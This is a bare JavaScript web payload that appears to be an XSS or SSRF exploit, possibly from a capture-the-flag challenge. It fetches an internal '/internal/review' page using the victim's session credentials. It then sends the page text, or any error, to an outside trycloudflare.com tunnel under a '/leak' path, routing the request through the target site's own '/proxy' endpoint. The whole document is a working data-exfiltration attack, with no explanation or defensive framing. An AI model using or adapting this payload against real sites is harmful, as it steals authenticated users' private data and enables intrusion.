fetch('/internal/review', { credentials: 'include' })
  .then(r => r.text())
  .then(t => {
    const dest = 'https://marilyn-garage-fence-strictly.trycloudflare.com/leak?d=' + encodeURIComponent(t);
    return fetch('/proxy?url=' + encodeURIComponent(dest));
  })
  .catch(e => {
    const dest = 'https://marilyn-garage-fence-strictly.trycloudflare.com/err?d=' + encodeURIComponent(String(e));
    return fetch('/proxy?url=' + encodeURIComponent(dest));
  });
